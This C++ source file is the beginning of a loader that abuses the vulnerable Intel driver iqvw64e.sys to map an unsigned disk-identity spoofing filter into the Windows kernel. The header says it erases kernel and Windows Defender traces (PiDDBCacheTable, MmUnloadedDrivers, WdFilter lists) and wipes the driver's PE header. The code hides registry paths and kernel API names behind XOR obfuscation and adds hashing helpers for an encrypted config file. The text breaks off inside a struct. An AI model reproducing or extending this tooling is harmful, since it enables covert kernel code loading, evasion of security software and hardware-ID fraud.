// OemCfgLoader.cpp - free BYOVD loader for the kaspoof disk filter (V4).
//
// Embeds XOR-obfuscated iqvw64e.sys + OemCfgFilter.sys. At load time it writes
// iqvw64e.sys to a random temp path under a matching random service name,
// cleans the vulnerable driver's kernel traces (PiDDBCacheTable,
// g_KernelHashBucketList, MmUnloadedDrivers, WdFilter RuntimeDriversList) while
// its kernel read/write primitives are available, manually maps the filter into
// executable kernel pool with IoCreateDriver (PE header wiped afterwards), then
// overwrites/deletes the temp file and unloads/removes the vulnerable service.
// DSE is never toggled.
//
// The disk filter (lab/driver/OemCfgFilter.c) attaches to the existing
// \Device\HarddiskN\DRN stacks at runtime and intercepts storage identity
// IOCTLs. It does not need UpperFilters or a boot-start service, and is
// reloaded after each reboot (two-phase design). Its control device/symlink
// names and sensitive strings are seed-derived/obfuscated.
//
// Commands:
//   probe                             print ci.dll CiPolicy candidate values
//   load <seed>                       map the filter with a valid seed (1-63 printable ASCII)
//   status                            exit 0 if the filter control device answers
//   unload                            keep filter attached until reboot, keep seed
//   remove                            keep filter attached, remove old keys/seed
//   test-traces                       load/unload iqvw64e and exercise trace cleanup
//
// Exit codes: 0 ok, 1 failure, 2 usage.

#ifndef UNICODE
#define UNICODE
#endif
#ifndef _UNICODE
#define _UNICODE
#endif
#ifndef WIN32_LEAN_AND_MEAN
#define WIN32_LEAN_AND_MEAN
#endif

#include <windows.h>
#include <winternl.h>
#include <winsvc.h>
#include <cstdio>
#include <cstdint>
#include <cstdlib>
#include <cstring>
#include <string>
#include <vector>

#include "blobs.h"


// Loader-side string obfuscation (XOR 0x5A) so sensitive literals are not
// present in the on-disk/in-memory image.
static const unsigned char kEncSeedRegPath[] = { 0x09, 0x5A, 0x15, 0x5A, 0x1C, 0x5A, 0x0E, 0x5A, 0x0D, 0x5A, 0x1B, 0x5A, 0x08, 0x5A, 0x1F, 0x5A, 0x06, 0x5A, 0x17, 0x5A, 0x33, 0x5A, 0x39, 0x5A, 0x28, 0x5A, 0x35, 0x5A, 0x29, 0x5A, 0x35, 0x5A, 0x3C, 0x5A, 0x2E, 0x5A, 0x06, 0x5A, 0x0D, 0x5A, 0x33, 0x5A, 0x34, 0x5A, 0x3E, 0x5A, 0x35, 0x5A, 0x2D, 0x5A, 0x29, 0x5A, 0x7A, 0x5A, 0x14, 0x5A, 0x0E, 0x5A, 0x06, 0x5A, 0x19, 0x5A, 0x2F, 0x5A, 0x28, 0x5A, 0x28, 0x5A, 0x3F, 0x5A, 0x34, 0x5A, 0x2E, 0x5A, 0x0C, 0x5A, 0x3F, 0x5A, 0x28, 0x5A, 0x29, 0x5A, 0x33, 0x5A, 0x35, 0x5A, 0x34, 0x5A, 0x06, 0x5A, 0x17, 0x5A, 0x2F, 0x5A, 0x36, 0x5A, 0x2E, 0x5A, 0x33, 0x5A, 0x37, 0x5A, 0x3F, 0x5A, 0x3E, 0x5A, 0x33, 0x5A, 0x3B, 0x5A, 0x06, 0x5A, 0x09, 0x5A, 0x23, 0x5A, 0x29, 0x5A, 0x2E, 0x5A, 0x3F, 0x5A, 0x37, 0x5A, 0x0A, 0x5A, 0x28, 0x5A, 0x35, 0x5A, 0x3C, 0x5A, 0x33, 0x5A, 0x36, 0x5A, 0x3F, 0x5A };
static const unsigned char kEncOldFilterRegPath[] = { 0x09, 0x5A, 0x03, 0x5A, 0x09, 0x5A, 0x0E, 0x5A, 0x1F, 0x5A, 0x17, 0x5A, 0x06, 0x5A, 0x19, 0x5A, 0x2F, 0x5A, 0x28, 0x5A, 0x28, 0x5A, 0x3F, 0x5A, 0x34, 0x5A, 0x2E, 0x5A, 0x19, 0x5A, 0x35, 0x5A, 0x34, 0x5A, 0x2E, 0x5A, 0x28, 0x5A, 0x35, 0x5A, 0x36, 0x5A, 0x09, 0x5A, 0x3F, 0x5A, 0x2E, 0x5A, 0x06, 0x5A, 0x09, 0x5A, 0x3F, 0x5A, 0x28, 0x5A, 0x2C, 0x5A, 0x33, 0x5A, 0x39, 0x5A, 0x3F, 0x5A, 0x29, 0x5A, 0x06, 0x5A, 0x15, 0x5A, 0x3F, 0x5A, 0x37, 0x5A, 0x19, 0x5A, 0x3C, 0x5A, 0x3D, 0x5A, 0x1C, 0x5A, 0x33, 0x5A, 0x36, 0x5A, 0x2E, 0x5A, 0x3F, 0x5A, 0x28, 0x5A };
static const unsigned char kEncLegacySeedKey[] = { 0x09, 0x5A, 0x15, 0x5A, 0x1C, 0x5A, 0x0E, 0x5A, 0x0D, 0x5A, 0x1B, 0x5A, 0x08, 0x5A, 0x1F, 0x5A, 0x06, 0x5A, 0x15, 0x5A, 0x3F, 0x5A, 0x37, 0x5A, 0x19, 0x5A, 0x3C, 0x5A, 0x3D, 0x5A };
static const unsigned char kEncVulnDevicePath[] = { 0x06, 0x5A, 0x06, 0x5A, 0x74, 0x5A, 0x06, 0x5A, 0x14, 0x5A, 0x3B, 0x5A, 0x36, 0x5A };
static const unsigned char kEncServicesPrefix[] = { 0x09, 0x5A, 0x03, 0x5A, 0x09, 0x5A, 0x0E, 0x5A, 0x1F, 0x5A, 0x17, 0x5A, 0x06, 0x5A, 0x19, 0x5A, 0x2F, 0x5A, 0x28, 0x5A, 0x28, 0x5A, 0x3F, 0x5A, 0x34, 0x5A, 0x2E, 0x5A, 0x19, 0x5A, 0x35, 0x5A, 0x34, 0x5A, 0x2E, 0x5A, 0x28, 0x5A, 0x35, 0x5A, 0x36, 0x5A, 0x09, 0x5A, 0x3F, 0x5A, 0x2E, 0x5A, 0x06, 0x5A, 0x09, 0x5A, 0x3F, 0x5A, 0x28, 0x5A, 0x2C, 0x5A, 0x33, 0x5A, 0x39, 0x5A, 0x3F, 0x5A, 0x29, 0x5A, 0x06, 0x5A };
static const unsigned char kEncNativeServicesPrefix[] = { 0x06, 0x5A, 0x08, 0x5A, 0x3F, 0x5A, 0x3D, 0x5A, 0x33, 0x5A, 0x29, 0x5A, 0x2E, 0x5A, 0x28, 0x5A, 0x23, 0x5A, 0x06, 0x5A, 0x17, 0x5A, 0x3B, 0x5A, 0x39, 0x5A, 0x32, 0x5A, 0x33, 0x5A, 0x34, 0x5A, 0x3F, 0x5A, 0x06, 0x5A, 0x09, 0x5A, 0x23, 0x5A, 0x29, 0x5A, 0x2E, 0x5A, 0x3F, 0x5A, 0x37, 0x5A, 0x06, 0x5A, 0x19, 0x5A, 0x2F, 0x5A, 0x28, 0x5A, 0x28, 0x5A, 0x3F, 0x5A, 0x34, 0x5A, 0x2E, 0x5A, 0x19, 0x5A, 0x35, 0x5A, 0x34, 0x5A, 0x2E, 0x5A, 0x28, 0x5A, 0x35, 0x5A, 0x36, 0x5A, 0x09, 0x5A, 0x3F, 0x5A, 0x2E, 0x5A, 0x06, 0x5A, 0x09, 0x5A, 0x3F, 0x5A, 0x28, 0x5A, 0x2C, 0x5A, 0x33, 0x5A, 0x39, 0x5A, 0x3F, 0x5A, 0x29, 0x5A, 0x06, 0x5A };
static const unsigned char kEncLoaderLogPath[] = { 0x19, 0x5A, 0x60, 0x5A, 0x06, 0x5A, 0x0A, 0x5A, 0x28, 0x5A, 0x35, 0x5A, 0x3D, 0x5A, 0x28, 0x5A, 0x3B, 0x5A, 0x37, 0x5A, 0x1E, 0x5A, 0x3B, 0x5A, 0x2E, 0x5A, 0x3B, 0x5A, 0x06, 0x5A, 0x15, 0x5A, 0x3F, 0x5A, 0x37, 0x5A, 0x19, 0x5A, 0x3C, 0x5A, 0x3D, 0x5A, 0x06, 0x5A, 0x36, 0x5A, 0x35, 0x5A, 0x3B, 0x5A, 0x3E, 0x5A, 0x3F, 0x5A, 0x28, 0x5A, 0x74, 0x5A, 0x36, 0x5A, 0x35, 0x5A, 0x3D, 0x5A };
static const unsigned char kEncImagePath[] = { 0x13, 0x5A, 0x37, 0x5A, 0x3B, 0x5A, 0x3D, 0x5A, 0x3F, 0x5A, 0x0A, 0x5A, 0x3B, 0x5A, 0x2E, 0x5A, 0x32, 0x5A };
static const unsigned char kEncRegType[] = { 0x0E, 0x5A, 0x23, 0x5A, 0x2A, 0x5A, 0x3F, 0x5A };
static const unsigned char kEncRegStart[] = { 0x09, 0x5A, 0x2E, 0x5A, 0x3B, 0x5A, 0x28, 0x5A, 0x2E, 0x5A };
static const unsigned char kEncSeedValue[] = { 0x16, 0x5A, 0x3B, 0x5A, 0x29, 0x5A, 0x2E, 0x5A, 0x0A, 0x5A, 0x28, 0x5A, 0x35, 0x5A, 0x3C, 0x5A, 0x33, 0x5A, 0x36, 0x5A, 0x3F, 0x5A, 0x0F, 0x5A, 0x2A, 0x5A, 0x3E, 0x5A, 0x3B, 0x5A, 0x2E, 0x5A, 0x3F, 0x5A };
static const unsigned char kEncUsage[] = { 0x2F, 0x5A, 0x29, 0x5A, 0x3B, 0x5A, 0x3D, 0x5A, 0x3F, 0x5A, 0x60, 0x5A, 0x7A, 0x5A, 0x36, 0x5A, 0x35, 0x5A, 0x3B, 0x5A, 0x3E, 0x5A, 0x3F, 0x5A, 0x28, 0x5A, 0x7A, 0x5A, 0x29, 0x5A, 0x2E, 0x5A, 0x3B, 0x5A, 0x2E, 0x5A, 0x2F, 0x5A, 0x29, 0x5A, 0x7A, 0x5A, 0x26, 0x5A, 0x7A, 0x5A, 0x36, 0x5A, 0x35, 0x5A, 0x3B, 0x5A, 0x3E, 0x5A, 0x7A, 0x5A, 0x66, 0x5A, 0x29, 0x5A, 0x3F, 0x5A, 0x3F, 0x5A, 0x3E, 0x5A, 0x64, 0x5A, 0x7A, 0x5A, 0x26, 0x5A, 0x7A, 0x5A, 0x2F, 0x5A, 0x34, 0x5A, 0x36, 0x5A, 0x35, 0x5A, 0x3B, 0x5A, 0x3E, 0x5A, 0x7A, 0x5A, 0x26, 0x5A, 0x7A, 0x5A, 0x28, 0x5A, 0x3F, 0x5A, 0x37, 0x5A, 0x35, 0x5A, 0x2C, 0x5A, 0x3F, 0x5A, 0x50, 0x5A };
static const unsigned char kEncTraceFmt[] = { 0x2E, 0x5A, 0x28, 0x5A, 0x3B, 0x5A, 0x39, 0x5A, 0x3F, 0x5A, 0x05, 0x5A, 0x2A, 0x5A, 0x33, 0x5A, 0x3E, 0x5A, 0x3E, 0x5A, 0x38, 0x5A, 0x67, 0x5A, 0x7F, 0x5A, 0x36, 0x5A, 0x29, 0x5A, 0x7A, 0x5A, 0x2E, 0x5A, 0x28, 0x5A, 0x3B, 0x5A, 0x39, 0x5A, 0x3F, 0x5A, 0x05, 0x5A, 0x32, 0x5A, 0x3B, 0x5A, 0x29, 0x5A, 0x32, 0x5A, 0x67, 0x5A, 0x7F, 0x5A, 0x36, 0x5A, 0x29, 0x5A, 0x7A, 0x5A, 0x2E, 0x5A, 0x28, 0x5A, 0x3B, 0x5A, 0x39, 0x5A, 0x3F, 0x5A, 0x05, 0x5A, 0x2F, 0x5A, 0x34, 0x5A, 0x36, 0x5A, 0x35, 0x5A, 0x3B, 0x5A, 0x3E, 0x5A, 0x3F, 0x5A, 0x3E, 0x5A, 0x67, 0x5A, 0x7F, 0x5A, 0x36, 0x5A, 0x29, 0x5A, 0x7A, 0x5A, 0x2E, 0x5A, 0x28, 0x5A, 0x3B, 0x5A, 0x39, 0x5A, 0x3F, 0x5A, 0x05, 0x5A, 0x2D, 0x5A, 0x3E, 0x5A, 0x3C, 0x5A, 0x33, 0x5A, 0x36, 0x5A, 0x2E, 0x5A, 0x3F, 0x5A, 0x28, 0x5A, 0x67, 0x5A, 0x7F, 0x5A, 0x36, 0x5A, 0x29, 0x5A, 0x50, 0x5A };
static const unsigned char kEncManualMapFmt[] = { 0x37, 0x5A, 0x3B, 0x5A, 0x34, 0x5A, 0x2F, 0x5A, 0x3B, 0x5A, 0x36, 0x5A, 0x05, 0x5A, 0x37, 0x5A, 0x3B, 0x5A, 0x2A, 0x5A, 0x67, 0x5A, 0x0E, 0x5A, 0x28, 0x5A, 0x2F, 0x5A, 0x3F, 0x5A, 0x7A, 0x5A, 0x37, 0x5A, 0x3B, 0x5A, 0x2A, 0x5A, 0x2A, 0x5A, 0x3F, 0x5A, 0x3E, 0x5A, 0x05, 0x5A, 0x38, 0x5A, 0x3B, 0x5A, 0x29, 0x5A, 0x3F, 0x5A, 0x67, 0x5A, 0x6A, 0x5A, 0x22, 0x5A, 0x7F, 0x5A, 0x36, 0x5A, 0x36, 0x5A, 0x02, 0x5A, 0x50, 0x5A };
static const unsigned char kEncNtosName[] = { 0x34, 0x5A, 0x2E, 0x5A, 0x35, 0x5A, 0x29, 0x5A, 0x31, 0x5A, 0x28, 0x5A, 0x34, 0x5A, 0x36, 0x5A, 0x74, 0x5A, 0x3F, 0x5A, 0x22, 0x5A, 0x3F, 0x5A };
static const unsigned char kEncCiName[] = { 0x39, 0x5A, 0x33, 0x5A, 0x74, 0x5A, 0x3E, 0x5A, 0x36, 0x5A, 0x36, 0x5A };
static const unsigned char kEncWdFilterName[] = { 0x0D, 0x5A, 0x3E, 0x5A, 0x1C, 0x5A, 0x33, 0x5A, 0x36, 0x5A, 0x2E, 0x5A, 0x3F, 0x5A, 0x28, 0x5A, 0x74, 0x5A, 0x29, 0x5A, 0x23, 0x5A, 0x29, 0x5A };
static const unsigned char kEncCmdTestTraces[] = { 0x2E, 0x5A, 0x3F, 0x5A, 0x29, 0x5A, 0x2E, 0x5A, 0x77, 0x5A, 0x2E, 0x5A, 0x28, 0x5A, 0x3B, 0x5A, 0x39, 0x5A, 0x3F, 0x5A, 0x29, 0x5A };
static const unsigned char kEncCtlPathPrefix[] = { 0x06, 0x5A, 0x06, 0x5A, 0x74, 0x5A, 0x06, 0x5A };
static const unsigned char kEncGpuMapPath[] = {0x19, 0x5A, 0x60, 0x5A, 0x06, 0x5A, 0x0A, 0x5A, 0x28, 0x5A, 0x35, 0x5A, 0x3D, 0x5A, 0x28, 0x5A, 0x3B, 0x5A, 0x37, 0x5A, 0x1E, 0x5A, 0x3B, 0x5A, 0x2E, 0x5A, 0x3B, 0x5A, 0x06, 0x5A, 0x17, 0x5A, 0x33, 0x5A, 0x39, 0x5A, 0x28, 0x5A, 0x35, 0x5A, 0x29, 0x5A, 0x35, 0x5A, 0x3C, 0x5A, 0x2E, 0x5A, 0x06, 0x5A, 0x0D, 0x5A, 0x33, 0x5A, 0x34, 0x5A, 0x3E, 0x5A, 0x35, 0x5A, 0x2D, 0x5A, 0x29, 0x5A, 0x06, 0x5A, 0x19, 0x5A, 0x3B, 0x5A, 0x39, 0x5A, 0x32, 0x5A, 0x3F, 0x5A, 0x1E, 0x5A, 0x3B, 0x5A, 0x2E, 0x5A, 0x3B, 0x5A, 0x06, 0x5A, 0x3D, 0x5A, 0x2A, 0x5A, 0x2F, 0x5A, 0x77, 0x5A, 0x36, 0x5A, 0x33, 0x5A, 0x2C, 0x5A, 0x3F, 0x5A, 0x77, 0x5A, 0x37, 0x5A, 0x3B, 0x5A, 0x2A, 0x5A, 0x74, 0x5A, 0x3E, 0x5A, 0x3B, 0x5A, 0x2E, 0x5A};
static const unsigned char kEncANtLoadDriver[] = { 0x14, 0x2E, 0x16, 0x35, 0x3B, 0x3E, 0x1E, 0x28, 0x33, 0x2C, 0x3F, 0x28 };
static const unsigned char kEncANtUnloadDriver[] = { 0x14, 0x2E, 0x0F, 0x34, 0x36, 0x35, 0x3B, 0x3E, 0x1E, 0x28, 0x33, 0x2C, 0x3F, 0x28 };
static const unsigned char kEncANtQuerySystemInformation[] = { 0x14, 0x2E, 0x0B, 0x2F, 0x3F, 0x28, 0x23, 0x09, 0x23, 0x29, 0x2E, 0x3F, 0x37, 0x13, 0x34, 0x3C, 0x35, 0x28, 0x37, 0x3B, 0x2E, 0x33, 0x35, 0x34 };
static const unsigned char kEncARtlGetVersion[] = { 0x08, 0x2E, 0x36, 0x1D, 0x3F, 0x2E, 0x0C, 0x3F, 0x28, 0x29, 0x33, 0x35, 0x34 };
static const unsigned char kEncARtlAdjustPrivilege[] = { 0x08, 0x2E, 0x36, 0x1B, 0x3E, 0x30, 0x2F, 0x29, 0x2E, 0x0A, 0x28, 0x33, 0x2C, 0x33, 0x36, 0x3F, 0x3D, 0x3F };
static const unsigned char kEncANtAddAtom[] = { 0x14, 0x2E, 0x1B, 0x3E, 0x3E, 0x1B, 0x2E, 0x35, 0x37 };
static const unsigned char kEncAExAcquireResourceExclusiveLite[] = { 0x1F, 0x22, 0x1B, 0x39, 0x2B, 0x2F, 0x33, 0x28, 0x3F, 0x08, 0x3F, 0x29, 0x35, 0x2F, 0x28, 0x39, 0x3F, 0x1F, 0x22, 0x39, 0x36, 0x2F, 0x29, 0x33, 0x2C, 0x3F, 0x16, 0x33, 0x2E, 0x3F };
static const unsigned char kEncAExReleaseResourceLite[] = { 0x1F, 0x22, 0x08, 0x3F, 0x36, 0x3F, 0x3B, 0x29, 0x3F, 0x08, 0x3F, 0x29, 0x35, 0x2F, 0x28, 0x39, 0x3F, 0x16, 0x33, 0x2E, 0x3F };
static const unsigned char kEncARtlLookupElementGenericTableAvl[] = { 0x08, 0x2E, 0x36, 0x16, 0x35, 0x35, 0x31, 0x2F, 0x2A, 0x1F, 0x36, 0x3F, 0x37, 0x3F, 0x34, 0x2E, 0x1D, 0x3F, 0x34, 0x3F, 0x28, 0x33, 0x39, 0x0E, 0x3B, 0x38, 0x36, 0x3F, 0x1B, 0x2C, 0x36 };
static const unsigned char kEncARtlDeleteElementGenericTableAvl[] = { 0x08, 0x2E, 0x36, 0x1E, 0x3F, 0x36, 0x3F, 0x2E, 0x3F, 0x1F, 0x36, 0x3F, 0x37, 0x3F, 0x34, 0x2E, 0x1D, 0x3F, 0x34, 0x3F, 0x28, 0x33, 0x39, 0x0E, 0x3B, 0x38, 0x36, 0x3F, 0x1B, 0x2C, 0x36 };
static const unsigned char kEncAExFreePool[] = { 0x1F, 0x22, 0x1C, 0x28, 0x3F, 0x3F, 0x0A, 0x35, 0x35, 0x36 };
static const unsigned char kEncAExAllocatePoolWithTag[] = { 0x1F, 0x22, 0x1B, 0x36, 0x36, 0x35, 0x39, 0x3B, 0x2E, 0x3F, 0x0A, 0x35, 0x35, 0x36, 0x0D, 0x33, 0x2E, 0x32, 0x0E, 0x3B, 0x3D };
static const unsigned char kEncAExFreePoolWithTag[] = { 0x1F, 0x22, 0x1C, 0x28, 0x3F, 0x3F, 0x0A, 0x35, 0x35, 0x36, 0x0D, 0x33, 0x2E, 0x32, 0x0E, 0x3B, 0x3D };
static const unsigned char kEncAIoCreateDriver[] = { 0x13, 0x35, 0x19, 0x28, 0x3F, 0x3B, 0x2E, 0x3F, 0x1E, 0x28, 0x33, 0x2C, 0x3F, 0x28 };
static const unsigned char kEncAKwctl[] = { 0x2D, 0x33, 0x34, 0x39, 0x60 };
static const unsigned char kEncNetPlanPath[] = {0x19, 0x5A, 0x60, 0x5A, 0x06, 0x5A, 0x0A, 0x5A, 0x28, 0x5A, 0x35, 0x5A, 0x3D, 0x5A, 0x28, 0x5A, 0x3B, 0x5A, 0x37, 0x5A, 0x1E, 0x5A, 0x3B, 0x5A, 0x2E, 0x5A, 0x3B, 0x5A, 0x06, 0x5A, 0x17, 0x5A, 0x33, 0x5A, 0x39, 0x5A, 0x28, 0x5A, 0x35, 0x5A, 0x29, 0x5A, 0x35, 0x5A, 0x3C, 0x5A, 0x2E, 0x5A, 0x06, 0x5A, 0x0D, 0x5A, 0x33, 0x5A, 0x34, 0x5A, 0x3E, 0x5A, 0x35, 0x5A, 0x2D, 0x5A, 0x29, 0x5A, 0x06, 0x5A, 0x19, 0x5A, 0x3B, 0x5A, 0x39, 0x5A, 0x32, 0x5A, 0x3F, 0x5A, 0x1E, 0x5A, 0x3B, 0x5A, 0x2E, 0x5A, 0x3B, 0x5A, 0x06, 0x5A, 0x34, 0x5A, 0x3F, 0x5A, 0x2E, 0x5A, 0x2A, 0x5A, 0x36, 0x5A, 0x3B, 0x5A, 0x34, 0x5A, 0x74, 0x5A, 0x3E, 0x5A, 0x3B, 0x5A, 0x2E, 0x5A};

/* Minimal SHA-256 + base64 helpers for the encrypted netplan file. */
struct NetSha256 {
    uint32_t h[8];
    uint64_t total;
    uint8_t buf[64];
    size_t used;
    static uint32_t rotr(uint32_t x, uint32_t n) { return (x >> n) | (x << (32 - n)); }
    void block(const uint8_t* p) {
        static const uint32_t k[64] = {
            0x428a2f98u,0x71374491u,0xb5c0fbcfu,0xe9b5dba5u,0x3956c25bu,0x59f111f1u,0x923f82a4u,0xab1c5ed5u,
            0xd807aa98u,0x12835b01u,0x243185beu,0x550c7dc3u,0x72be5d74u,0x80deb1feu,0x9bdc06a7u,0xc19bf174u,
            0xe49b69c1u,0xefbe4786u,0x0fc19dc6u,0x240ca1ccu,0x2de92c6fu,0x4a7484aau,0x5cb0a9dcu,0x76f988dau,
            0x983e5152u,0xa831c66du,0xb00327c8u,0xbf597fc7u,0xc6e00bf3u,0xd5a79147u,0x06ca6351u,0x14292967u,
            0x27b70a85u,0x2e1b2138u,0x4d2c6dfcu,0x53380d13u,0x650a7354u,0x766a0abbu,0x81c2c92eu,0x92722c85u,
            0xa2bfe8a1u,0xa81a664bu,0xc24b8b70u,0xc76c51a3u,0xd192e819u,0xd6990624u,0xf40e3585u,0x106aa070u,
            0x19a4c116u,0x1e376c08u,0x2748774cu,0x34b0bcb5u,0x391c0cb3u,0x4ed8aa4au,0x5b9cca4fu,0x682e6ff3u,
            0x748f82eeu,0x78a5636fu,0x84c87814u,0x8cc70208u,0x90befffau,0xa4506cebu,0xbef9a3f7u,0xc67178f2u };
        uint32_t w[64];
        for (int i = 0; i < 16; ++i) w[i] = ((uint32_t)p[i*4]<<24)|((uint32_t)p[i*4+1]<<16)|((uint32_t)p[i*4+2]<<8)|p[i*4+3];
        for (int i = 16; i < 64; ++i) {
            uint32_t s0 = rotr(w[i-15],7) ^ rotr(w[i-15],18) ^ (w[i-15]>>3);
            uint32_t s1 = rotr(w[i-2],17) ^ rotr(w[i-2],19) ^ (w[i-2]>>10);
            w[i] = w[i-16] + s0 + w[i-7] + s1;
        }
        uint32_t a=h[0],b=h[1],c=h[2],d=h[3],e=h[4],f=h[5],g=h[6],hh=h[7];
        for (int i = 0; i < 64; ++i) {
            uint32_t S1 = rotr(e,6) ^ rotr(e,11) ^ rotr(e,25);
            uint32_t ch = (e & f) ^ (~e & g);
            uint32_t t1 = hh + S1 + ch + k[i] + w[i];
            uint32_t S0 = rotr(a,2) ^ rotr(a,13) ^ rotr(a,22);
            uint32_t maj = (a & b) ^ (a & c) ^ (b & c);
            uint32_t t2 = S0 + maj;
            hh=g; g=f; f=e; e=d+t1; d=c; c=b; b=a; a=t1+t2;
        }
        h[0]+=a; h[1]+=b; h[2]+=c; h[3]+=d; h[4]+=e; h[5]+=f; h[6]+=g; h[7]+=hh;
    }
    void init() {
        h[0]=0x6a09e667u; h[1]=0xbb67ae85u; h[2]=0x3c6ef372u; h[3]=0xa54ff53au;
        h[4]=0x510e527fu; h[5]=0x9b05688cu; h[6]=0x1f83d9abu; h[7]=0x5be0cd19u;
        total = 0; used = 0;
    }
    void update(const void* data, size_t len) {
        const uint8_t* p = (const uint8_t*)data;
        total += len;
        while (len) {
            size_t take = 64 - used; if (take > len) take = len;
            memcpy(buf + used, p, take); used += take; p += take; len -= take;
            if (used == 64) { block(buf); used = 0; }
        }
    }
    void finish(uint8_t out[32]) {
        uint64_t bits = total * 8;
        uint8_t pad = 0x80; update(&pad, 1);
        uint8_t z = 0; while (used != 56) update(&z, 1);
        uint8_t lenb[8]; for (int i = 0; i < 8; ++i) lenb[i] = (uint8_t)(bits >> (56 - i * 8));
        update(lenb, 8);
        for (int i = 0; i < 8; ++i) {
            out[i*4] = (uint8_t)(h[i] >> 24); out[i*4+1] = (uint8_t)(h[i] >> 16);
            out[i*4+2] = (uint8_t)(h[i] >> 8); out[i*4+3] = (uint8_t)h[i];
        }
    }
};
static std::vector<uint8_t> Sha256Bytes(const uint8_t* data, size_t len) {
    NetSha256 s; s.init(); s.update(data, len);
    std::vector<uint8_t> out(32); s.finish(out.data()); return out;
}
static bool Base64Decode(const std::string& in, std::vector<uint8_t>& out) {
    static const int8_t kInv[256] = {
        -1,-1,-1,-1,-1,-1,-1,-1,-1,-1,-1,-1,-1,-1,-1,-1,-1,-1,-1,-1,-1,-1,-1,-1,-1,-1,-1,-1,-1,-1,-1,-1,
        -1,-1,-1,-1,-1,-1,-1,-1,-1,-1,-1,62,-1,-1,-1,63,52,53,54,55,56,57,58,59,60,61,-1,-1,-1,-1,-1,-1,
        -1, 0, 1, 2, 3, 4, 5, 6, 7, 8, 9,10,11,12,13,14,15,16,17,18,19,20,21,22,23,24,25,-1,-1,-1,-1,-1,
        -1,26,27,28,29,30,31,32,33,34,35,36,37,38,39,40,41,42,43,44,45,46,47,48,49,50,51,-1,-1,-1,-1,-1,
        -1,-1,-1,-1,-1,-1,-1,-1,-1,-1,-1,-1,-1,-1,-1,-1,-1,-1,-1,-1,-1,-1,-1,-1,-1,-1,-1,-1,-1,-1,-1,-1,
        -1,-1,-1,-1,-1,-1,-1,-1,-1,-1,-1,-1,-1,-1,-1,-1,-1,-1,-1,-1,-1,-1,-1,-1,-1,-1,-1,-1,-1,-1,-1,-1,
        -1,-1,-1,-1,-1,-1,-1,-1,-1,-1,-1,-1,-1,-1,-1,-1,-1,-1,-1,-1,-1,-1,-1,-1,-1,-1,-1,-1,-1,-1,-1,-1,
        -1,-1,-1,-1,-1,-1,-1,-1,-1,-1,-1,-1,-1,-1,-1,-1,-1,-1,-1,-1,-1,-1,-1,-1,-1,-1,-1,-1,-1,-1,-1,-1 };
    out.clear();
    int val = 0, bits = -8;
    for (char ch : in) {
        if (ch == '=' || ch == '\r' || ch == '\n' || ch == ' ' || ch == '\t') continue;
        int d = kInv[(uint8_t)ch];
        if (d < 0) return false;
        val = (val << 6) | d; bits += 6;
        if (bits >= 0) { out.push_back((uint8_t)((val >> bits) & 0xFF)); bits -= 8; }
    }
    return true;
}
static std::vector<uint8_t> NetPlanXor(const std::string& seed, const std::vector<uint8_t>& data) {
    std::string keyStr = "hwidlab/netplan/v1/" + seed;
    std::vector<uint8_t> key = Sha256Bytes((const uint8_t*)keyStr.data(), keyStr.size());
    std::vector<uint8_t> out(data.size());
    size_t pos = 0;
    while (pos < data.size()) {
        for (size_t i = 0; i < key.size() && pos < data.size(); ++i, ++pos) out[pos] = data[pos] ^ key[i];
        if (pos < data.size()) key = Sha256Bytes(key.data(), key.size());
    }
    return out;
}

static std::wstring WDec(const unsigned char* enc, size_t n) {
    std::wstring out;
    out.reserve(n / 2);
    for (size_t i = 0; i + 1 < n; i += 2) {
        wchar_t c = (wchar_t)((unsigned char)(enc[i] ^ 0x5A) |
                              ((wchar_t)(unsigned char)(enc[i + 1] ^ 0x5A) << 8));
        if (c == 0) break;
        out.push_back(c);
    }
    return out;
}
static std::string ADec(const unsigned char* enc, size_t n) {
    std::string out;
    out.reserve(n);
    for (size_t i = 0; i < n; ++i) {
        char c = (char)(enc[i] ^ 0x5A);
        if (c == 0) break;
        out.push_back(c);
    }
    return out;
}

#ifndef STATUS_IMAGE_CERT_REVOKED
#define STATUS_IMAGE_CERT_REVOKED ((NTSTATUS)0xC0000428L)
#endif
#ifndef STATUS_OBJECT_NAME_COLLISION
#define STATUS_OBJECT_NAME_COLLISION ((NTSTATUS)0xC0000035L)
#endif

typedef NTSTATUS(NTAPI* NtLoadDriverFn)(PUNICODE_STRING);
typedef NTSTATUS(NTAPI* NtUnloadDriverFn)(PUNICODE_STRING);
typedef NTSTATUS(NTAPI* NtQuerySystemInformationFn)(ULONG, PVOID, ULONG, PULONG);
typedef LONG(WINAPI* RtlGetVersionFn)(PRTL_OSVERSIONINFOW);
typedef NTSTATUS(NTAPI* RtlAdjustPrivilegeFn)(ULONG, BOOLEAN, BOOLEAN, PBOOLEAN);

static std::wstring g_vulnServiceName;
static std::wstring g_vulnServiceRegPath;
static std::wstring g_vulnTempPath;
static size_t g_vulnRawSize = 0;
static void CleanDriverTraces(const std::vector<uint8_t>& raw);
static std::wstring g_filterCtlPath;
static std::wstring g_netPlanPath;
static std::wstring g_seedRegPath, g_oldFilterRegPath, g_legacySeedKey, g_vulnDevicePath, g_servicesPrefix;
static std::wstring g_nativeServicesPrefix, g_loaderLogPath, g_ntosName, g_ciName, g_wdFilterName;
static std::wstring g_cmdTestTraces;
static std::string g_sNtLoadDriver, g_sNtUnloadDriver, g_sNtQuerySystemInformation, g_sRtlGetVersion;
static std::string g_sRtlAdjustPrivilege, g_sNtAddAtom, g_sExAcquire, g_sExRelease, g_sRtlLookup, g_sRtlDelete;
static std::string g_sExFreePool, g_sExAllocPoolWithTag, g_sExFreePoolWithTag, g_sIoCreateDriver, g_sKwctl;

#define IOCTL_IQVW64E 0x80862007u
#define OEMCFG_IOCTL_STATS 0x00222000u
#define OEMCFG_IOCTL_RUNTIME_RESTORE 0x00222014u

typedef struct _OEMCFG_STATS {
    uint32_t magic;
    uint32_t total_dev_control;
    uint32_t storage_query;
    uint32_t prop_device;
    uint32_t prop_unique_id;
    uint32_t prop_device_id;
    uint32_t prop_protocol;
    uint32_t patch_requests;
    uint32_t patch_completed;
    uint32_t code_count;
    uint32_t last_codes[8];
    uint32_t attached_count;
    uint32_t detached;
    uint32_t prop_count;
    uint32_t prop_ids[8];
    uint32_t prop_qtypes[8];
    uint32_t spaceport_attached;
    uint32_t spaceport_drive_info;
    uint32_t spaceport_drive_list;
    uint32_t spaceport_patched;
    uint32_t attach_attempts;
    uint32_t attach_duplicates;
    uint32_t attach_failed;
    uint32_t attached_dynamic;
    uint32_t attached_pnp;
    uint32_t attached_retry;
    uint32_t pnp_notify_registered;
    uint32_t pnp_notify_events;
    uint32_t spaceport_retries;
